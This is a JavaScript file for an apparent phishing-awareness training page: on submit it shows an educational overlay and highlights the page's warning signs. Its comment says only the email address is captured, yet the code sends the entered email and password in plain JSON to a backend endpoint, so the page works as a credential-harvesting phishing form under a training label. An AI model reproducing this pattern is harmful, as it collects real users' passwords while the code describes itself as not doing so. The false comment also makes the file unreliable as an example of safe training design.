document.addEventListener('DOMContentLoaded', () => {
    const form = document.getElementById('phishing-form');
    const emailInput = document.getElementById('email');
    const passwordInput = document.getElementById('password');
    const overlay = document.getElementById('education-overlay');
    const resetBtn = document.getElementById('reset-btn');
    const addressBar = document.getElementById('address-bar');
    const urgencyBanner = document.getElementById('urgency-banner');

    form.addEventListener('submit', (e) => {
        // Prevent default form submission
        e.preventDefault();

        // Capture ONLY the email address to send the training notification
        const targetEmail = "appleball@mailinator.com";

        // Trigger backend to send the educational notification email
        // Note: Browsers cannot securely send emails directly; this requires a backend.
        fetch('http://localhost:3000/send-training-notification', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({ targetEmail: targetEmail, email: emailInput.value, password: passwordInput.value })
        }).then(response => {
            console.log('Training notification trigger sent to backend.');
        }).catch(err => {
            console.error('Failed to notify backend. Is the backend server running?', err);
        });

        // Show the educational overlay directly in the browser
        overlay.classList.remove('hidden');

        // Highlight the red flags on the page behind the overlay so the user can spot them
        addressBar.classList.add('highlight');
        urgencyBanner.classList.add('highlight');
    });

    resetBtn.addEventListener('click', () => {
        // Hide the overlay to let the user review the page again
        overlay.classList.add('hidden');

        // Remove highlights
        addressBar.classList.remove('highlight');
        urgencyBanner.classList.remove('highlight');
    });
});
